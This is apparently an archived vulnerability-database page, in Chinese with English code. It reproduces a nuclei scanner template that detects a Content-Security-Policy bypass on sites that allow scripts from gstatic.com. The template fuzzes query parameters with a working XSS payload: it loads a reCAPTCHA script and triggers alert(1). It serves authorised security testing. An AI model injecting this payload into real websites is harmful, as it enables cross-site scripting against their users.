---
title: 'gstatic-recaptcha-csp-bypass: Content-Security-Policy Bypass - GStatic reCAPTCHA'
cve: ''
severity: 中危
type: ''
vendor: ''
product: GStatic reCAPTCHA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/gstatic-recaptcha-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/vM7IC2QRU8LH3R4Xpvgnggkoucvkm1cSof9N-0JV0hTBkA7l3GtnxboPF4wcVO6HfI_U9qIu1d5Yep3QX_9qxMGCRB5_wjgYVf5k-Ep0nollCHBJXfDOuvPMOzilV8cg_QY
references:
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.linkedin.com/posts/robbe-van-roey_csp-bypass-for-wwwgstaticcom-%F0%9D%9A%9C-activity-7307684957022224385-3SAm
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://s4e.io/tools/gstatic-recaptcha-content-security-policy-bypass-scanner
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/13246306429
- https://hackerone.com/reports/2279346
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
---

# gstatic-recaptcha-csp-bypass: Content-Security-Policy Bypass - GStatic reCAPTCHA

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vM7IC2QRU8LH3R4Xpvgnggkoucvkm1cSof9N-0JV0hTBkA7l3GtnxboPF4wcVO6HfI_U9qIu1d5Yep3QX_9qxMGCRB5_wjgYVf5k-Ep0nollCHBJXfDOuvPMOzilV8cg_QY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：GStatic reCAPTCHA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: gstatic-recaptcha-csp-bypass

info:
  name: Content-Security-Policy Bypass - GStatic reCAPTCHA
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,gstatic-recaptcha,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "gstatic.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: gstatic_recaptcha_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://www.gstatic.com/recaptcha/about/js/main.min.js"></script><img src=x ng-on-error="$event.target.ownerDocument.defaultView.alert(1)">'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "gstatic_recaptcha_csp_xss == true"
# digest: 4a0a00473045022053e48d885662675efef81f8f6bd9678f13dc953f42c2bda4d1241a6f2671f415022100cfb20a9ff345935240ec301f202e136e5756172cb79f6c87ab95658ccf7537fd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gstatic-recaptcha-csp-bypass-content-security-policy-bypass-gstatic-recaptcha.yaml`](../../pocs/2025/2025_gstatic-recaptcha-csp-bypass-content-security-policy-bypass-gstatic-recaptcha.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/gstatic-recaptcha-csp-bypass.yaml
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.linkedin.com/posts/robbe-van-roey_csp-bypass-for-wwwgstaticcom-%F0%9D%9A%9C-activity-7307684957022224385-3SAm
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://s4e.io/tools/gstatic-recaptcha-content-security-policy-bypass-scanner
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/13246306429
- https://hackerone.com/reports/2279346
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
